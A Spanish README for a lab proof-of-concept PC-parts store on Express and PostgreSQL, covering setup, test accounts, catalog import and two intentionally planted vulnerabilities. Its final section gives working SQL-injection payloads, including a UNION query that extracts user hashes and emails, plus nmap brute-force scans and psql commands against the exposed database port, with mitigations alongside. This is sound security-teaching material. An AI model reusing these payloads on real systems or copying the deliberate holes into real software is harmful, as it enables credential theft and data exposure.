# nPCs

PoC local de una tienda de componentes para PC. Express genera HTML en español y consulta PostgreSQL con el driver `pg`. La tienda muestra existencias por producto y genera facturas académicas. El configurador permite estimar el costo de una PC.

| Rol | Flujo de demostración |
| --- | --- |
| Visitante | Inicio, catálogo, búsqueda, inicio de sesión y registro de comprador |
| Comprador | Compra de uno o varios componentes, factura imprimible e historial |
| Vendedor | Alta y edición de productos asignados, imagen, precio y existencias |
| Administrador | Alta, consulta, edición y baja de productos y usuarios, asignación de vendedores y gestión de inventario |

La factura es un comprobante académico. Conserva el nombre, la tienda, el precio y la cantidad de cada línea, incluso si cambia la oferta. La compra actualiza las existencias en una transacción y evita duplicados si se reenvía el mismo formulario. Las cuentas con actividad asociada se conservan para proteger el historial.

## Despliegue en Ubuntu Server (laboratorio)

La PR 6 dispone de una [guía unificada de despliegue, endurecimiento HTTP y restauración de PostgreSQL](deploy/GUIA-DESPLIEGUE-UBUNTU.md). Describe la instalación de la aplicación en Ubuntu Server 26.04.1 con Nginx en puerto 80, Express mediante systemd y PostgreSQL 18 en Docker Compose, además de la restauración del respaldo de referencia, el escenario de inicialización nueva y las pruebas de reinicio y acceso por DHCP.

Los archivos de configuración versionados son [`deploy/nginx/npcs-hardened-http.conf`](deploy/nginx/npcs-hardened-http.conf) y [`deploy/systemd/npcs.service`](deploy/systemd/npcs.service). Los secretos (`backend/.env`) y respaldos no se suben al repositorio. Esta instalación HTTP se limita a una red de laboratorio aislada y autorizada, con cuentas ficticias; no es apta para una red pública. La publicación deliberada de PostgreSQL en TCP 55432 solo se habilita en el segmento permitido.

## Ejecutar en local

Requisitos: Node 22.15 o posterior, npm y Docker con Compose. Ejecuta desde `backend`.

1. En una instalación nueva, copia `.env.example` a `.env`. Define contraseñas distintas para el administrador de PostgreSQL (`POSTGRES_PASSWORD`) y para el rol de la aplicación (`DB_PASSWORD`). Define `SESSION_SECRET` y conserva `.env` fuera de Git.
2. Instala las dependencias e inicia PostgreSQL.

   ```powershell
   npm ci
   docker compose up -d --wait
   ```

3. En una base nueva ejecuta `npm run db:init` una vez. Si ya tiene los datos de nPCs, ejecuta `npm run db:upgrade`. La migración agrega el esquema de comercio y las categorías. Se puede repetir sin sobrescribir cuentas, ofertas ni builds.
4. Ejecuta `npm start` y abre [nPCs en local](http://127.0.0.1:5000).

Express usa `127.0.0.1:5000` por defecto. Compose publica PostgreSQL en `0.0.0.0:55432` (todas las interfaces) como **vulnerabilidad intencional de laboratorio**; en una instalación real debe volver a `127.0.0.1:55432`. `docker compose stop` conserva los datos del volumen `npcs_pgdata`.

### Cuentas y compra de prueba

- Comprador local: `comprador.prueba@npcs.test` / `CompraNPCs!2026`.
- Vendedor local: `vendedor.prueba@npcs.test` / `VentaNPCs!2026`.
- Administrador: el correo y el hash bcrypt se toman de `ADMIN_EMAIL` y `ADMIN_PASSWORD_HASH` en `.env`. Usa la contraseña asociada al hash. Guarda el hash entre comillas simples para que Compose trate sus signos de dólar como texto.

El CSV original aporta 500 procesadores y 257 precios. Los 243 registros sin precio quedan como borradores y pueden publicarse desde el administrador asignando vendedor, precio y existencias. Cada producto publicado tiene un solo inventario en nPCs. El PoC usa precios de referencia y carga 10 unidades ficticias por cada pieza importada con precio. La migración conserva las cantidades ya registradas, incluidas las piezas agotadas.

Abre una ficha con existencias en el catálogo y pulsa **Comprar**. Si el sitio te pide iniciar sesión, entra como comprador para volver a la pieza seleccionada. Elige la cantidad y pulsa **Generar factura**. Para elegir varias piezas a la vez, abre **Seleccionar compra** desde tu panel. Consulta la factura en **Mis facturas** y comprueba que bajó el stock en el catálogo.

El registro público crea cuentas de comprador. En **Administrar usuarios**, el administrador puede crear, editar y eliminar cuentas sin historial. La opción **Desactivar** cierra sus sesiones y conserva sus compras y configuraciones. **Reactivar** vuelve a habilitar el acceso.

En **Administrar inventario**, el administrador puede crear una ficha con precio y existencias, cambiar el vendedor responsable o elegir **Retirar del catálogo** para volver a dejarla como borrador. La retirada conserva la ficha y el historial. El vendedor actualiza sus piezas asignadas desde **Gestionar inventario**.

## Ampliar el catálogo y completar fotos

Desde `backend`, ejecuta estos comandos después de inicializar PostgreSQL.

```powershell
npm run db:import-parts -- --dry-run
npm run db:import-parts
npm run db:sync-images
npm run db:sync-images -- --apply
```

- `db:import-parts` agrega hasta 15 piezas con precio por cada una de las seis categorías que faltaban. Puedes cambiar el límite con `--limit`. La transacción conserva los datos existentes y se puede repetir sin duplicar piezas ni sobrescribir precios o stock. Cada fila guarda la revisión, el archivo y las especificaciones de origen. Los CSV y su licencia están en `backend/data/pc-part-dataset`. [Fuente del dataset](https://github.com/docyx/pc-part-dataset/tree/c52a04ca9465c83997ed335f7767b09a2005dd26/data/csv)
- `db:sync-images` comprueba las coincidencias del manifiesto `data/component-photos.json`. Con `--apply` guarda las fotos en `frontend/assets/components` y asocia sus créditos a cada ficha en PostgreSQL. Las fotos existentes conservan prioridad.
- `npm run db:link-indexed-photos -- --file <ruta-al-jsonl>` revisa coincidencias por nombre y especificaciones de la variante. Agrega `--apply` para guardar los enlaces y créditos de las coincidencias inequívocas. Para la prueba local, las fotos de este índice cargan desde el servidor de imágenes de PCPartPicker. [Índice de fotos utilizado](https://huggingface.co/datasets/ThigasFS/pcpartpicker-parts-dataset/tree/f7d09e1371dd6e11f13c5220af1824e97f327f3b)
- Si falta la foto del modelo o su enlace falla, el catálogo muestra una imagen local marcada como «Imagen ilustrativa». Las siete imágenes de `frontend/assets/component-examples` se generaron con ImageGen como fotos de estudio de componentes genéricos, sin marcas, centrados sobre un fondo gris claro.
- Para buscar más candidatos en Commons, ejecuta `npm run db:sync-images -- --discover --limit 12`. Revisa que el archivo muestre el modelo y la variante exactos. Agrega los títulos aprobados al manifiesto con `productId`, `name`, `category` y `commons`. Usa `--offset` para continuar la búsqueda cuando mantienes el mismo conjunto de fichas pendientes. [Reutilización de fotos de Commons](https://commons.wikimedia.org/wiki/Commons:Reusing_content_outside_Wikimedia)
- Para Icecat, configura tu usuario de Open Icecat o su token en `backend/.env`. El archivo `data/icecat-photos.example.json` muestra cómo buscar por marca y MPN. Puedes usar `gtin` en su lugar. Ejecuta `npm run db:sync-images -- --manifest data/icecat-photos.example.json` para revisar las coincidencias y agrega `--apply` para guardar las fotos autorizadas. El contenido de Icecat se proporciona tal cual. [Manual de Icecat](https://iceclog.com/manual-for-icecat-json-product-requests/)

## Estructura

```mermaid
flowchart LR
    A[Navegador] --> B[Express y HTML]
    B --> C[Catálogo, cuentas y builds]
    B --> D[Productos, existencias y facturas]
    C --> E[(PostgreSQL)]
    D --> E
```

- `backend/server.js` contiene el servidor, el catálogo, las sesiones, los roles y las vistas compartidas.
- `backend/commerce.js` contiene las rutas de compra, inventario y administración.
- `backend/schema.sql`, `backend/commerce-schema.sql` y `backend/catalog-schema.sql` definen las tablas y las extensiones de comercio y catálogo.
- `frontend` contiene estilos, recursos locales e interacciones del navegador.

## Verificación

Desde `backend`, ejecuta `npm run check`, `npm run test:integration` y `npm run test:commerce`. La prueba de integración espera los datos iniciales del CSV y la copia local de configuración de la migración. La suite de comercio usa un administrador temporal y elimina sus datos de prueba. El navegador se comprobó con capturas y pruebas de navegación entre 320 y 1920 px.

La versión de laboratorio incluye **exactamente dos vulnerabilidades intencionales**: inyección SQL en la búsqueda y PostgreSQL expuesto en el puerto `55432`. El resto de la aplicación conserva consultas parametrizadas, escape de salida, CSRF, control de roles, límite de intentos de login y cabeceras de seguridad.

## Vulnerabilidades intencionales (solo laboratorio)

> **Alcance:** estas vulnerabilidades existen únicamente para la VM aislada del Laboratorio 4, con datos ficticios y sin exposición a Internet. No deben trasladarse a una instalación real.

### 1. Inyección SQL (nivel de código)

- **Ubicación:** `backend/server.js`, ruta `GET /search` (buscador del encabezado).
- **Causa:** el parámetro `q` se concatena directamente dentro de la consulta SQL. Las demás consultas del proyecto usan parámetros (`$1` o `@nombre`).
- **Pista de laboratorio:** comentario HTML en el formulario del buscador y respuesta `503` mencionando PostgreSQL al provocar un error de sintaxis.
- **Dificultad:** media. El punto de entrada es público y el error de SQL confirma la inyección; la explotación requiere construir un `UNION` con el mismo número de columnas.

Detección y explotación:

1. Enviar una comilla simple para provocar el error de SQL:

   ```text
   http://<IP_VM>/search?q=%27
   ```

   La respuesta es `503` («Búsqueda no disponible») y el error queda en la consola del servidor.

2. Confirmar la inyección booleana. Con `' OR 1=1-- ` se muestran todos los productos; con `' AND 1=2-- ` no se muestra ninguno:

   ```text
   http://<IP_VM>/search?q=%27%20OR%201%3D1--%20
   ```

3. Extraer usuarios y hashes con un `UNION` de ocho columnas:

   ```sql
   ' UNION SELECT id,usuario,contrasena,correo_electronico,0,0,0,NULL FROM Cliente-- 
   ```

   ```text
   http://<IP_VM>/search?q=%27%20UNION%20SELECT%20id%2Cusuario%2Ccontrasena%2Ccorreo_electronico%2C0%2C0%2C0%2CNULL%20FROM%20Cliente--%20
   ```

   En las tarjetas se ve el usuario como nombre, el hash bcrypt como descripción y el correo como categoría. También se puede cambiar `Cliente` por `Tienda`.

- **Impacto:** lectura de cualquier tabla accesible por el rol de aplicación (`DB_USER`, sin privilegios de superusuario sobre PostgreSQL): cuentas, correos, hashes, facturas y datos personales. Los hashes son bcrypt, pero quedan expuestos a cracking offline.
- **Alcance controlado:** la consulta usa el protocolo extendido de PostgreSQL mediante el marcador `$1`. La inyección permite `UNION` y lectura, pero los payloads que intentan apilar instrucciones con `;` (por ejemplo `DROP` o `INSERT`) son rechazados. Así se protege la demo de daños accidentales.
- **Mitigación:** parametrizar el término y no concatenarlo:

  ```js
  const result = await pool.query(
      `SELECT ... WHERE p.nombre ILIKE $1 OR p.descripcion ILIKE $1 ...`,
      [`%${q}%`]
  );
  const found = result.rows;
  ```

  Además, validar la longitud y devolver un error genérico sin detalles de SQL.

### 2. Puerto de PostgreSQL expuesto (nivel de servidor)

- **Ubicación:** `backend/compose.yaml`.
- **Causa:** el mapeo `"55432:5432"` publica PostgreSQL en todas las interfaces de la VM. La aplicación solo necesita acceder por loopback, por lo que el puerto no debería estar disponible en la red.
- **Pista de laboratorio:** `/robots.txt` y comentario HTML en `/sobre-nosotros`.
- **Dificultad:** media. El puerto no es el estándar `5432`, así que un escaneo de los 1000 puertos más comunes puede no encontrarlo; un escaneo completo sí.

Detección y explotación:

```bash
nmap -p- -sV <IP_VM>
nmap -Pn -p 55432 -sV <IP_VM>
nmap -Pn -p 55432 --script pgsql-brute <IP_VM>
```

Resultado esperado:

```text
55432/tcp open  postgresql  PostgreSQL 18.x
```

En la VM de laboratorio se mantiene el superusuario `npcs` y el rol de aplicación `npcs_app` con contraseñas largas y aleatorias distintas, y se habilita un rol adicional de **solo lectura** (`readonly`) para demostrar el acceso directo sin riesgo de alterar ni destruir la base de datos:

```bash
psql "host=<IP_VM> port=55432 dbname=npcs user=readonly"
\dt
SELECT usuario, correo_electronico, contrasena FROM cliente;
```

- **Impacto:** se elimina la capa de Nginx y la lógica de la aplicación; la base queda expuesta a fuerza bruta de credenciales, extracción masiva de datos (por ejemplo con `SELECT` o `\copy`) y explotación de vulnerabilidades del motor PostgreSQL.
- **Alcance controlado:** el rol `readonly` no es superusuario ni dueño de las tablas; únicamente dispone de `SELECT` con `default_transaction_read_only = on` y `statement_timeout = '5s'`, por lo que cualquier intento de `DROP`, `DELETE`, `UPDATE` o `INSERT` es rechazado por PostgreSQL.
- **Mitigación:** volver a `127.0.0.1:55432:5432` en `backend/compose.yaml` (Docker gestiona reglas `iptables` al margen de `ufw`), eliminar el rol `readonly`, no publicar el servicio en la red y usar una red interna de Docker para la comunicación entre Express y PostgreSQL.

### Controles que evitan una tercera vulnerabilidad

| Categoría | Control presente |
| --- | --- |
| SQLi fuera de `/search` | Consultas parametrizadas con `$1`/`@nombre`; nombres de tabla desde listas internas |
| XSS | `escapeHtml` en toda salida dinámica, CSP estricta y `X-Content-Type-Options: nosniff` |
| CSRF | Token `_csrf` validado en todos los `POST` |
| Fuerza bruta | Límite de 8 intentos fallidos por IP+correo y límite por IP cada 15 minutos en login y registro con `trust proxy` para Nginx; mensaje genérico |
| IDOR | Facturas filtradas por `id_cliente`; productos y ofertas validados por tienda propietaria |
| RCE | Sin `eval`, `exec` ni `child_process` con datos del usuario |
| Content-Type | `res.type('html')` y tipos correctos en archivos estáticos; `nosniff` activo |
| Sesiones | bcrypt coste 12, rotación de ID al iniciar sesión, revocación al editar o desactivar cuentas, cookie firmada con `SESSION_SECRET` (`HttpOnly`, `SameSite=Lax`) y limpieza de sesiones expiradas |
| Errores | Mensajes genéricos; el detalle SQL solo se escribe en la consola del servidor |
| Directorios | `express.static` solo publica `frontend/assets`, `frontend/css` y `frontend/js` |

Verificación rápida de que no hay una tercera vulnerabilidad intencional:

```bash
npm run check
npm audit --omit=dev
```

La única inyección SQL deliberada está en `/search` y el único servicio extra expuesto es `55432`. El puerto `5000` (Express) permanece en loopback y el `5432` interno del contenedor no se publica.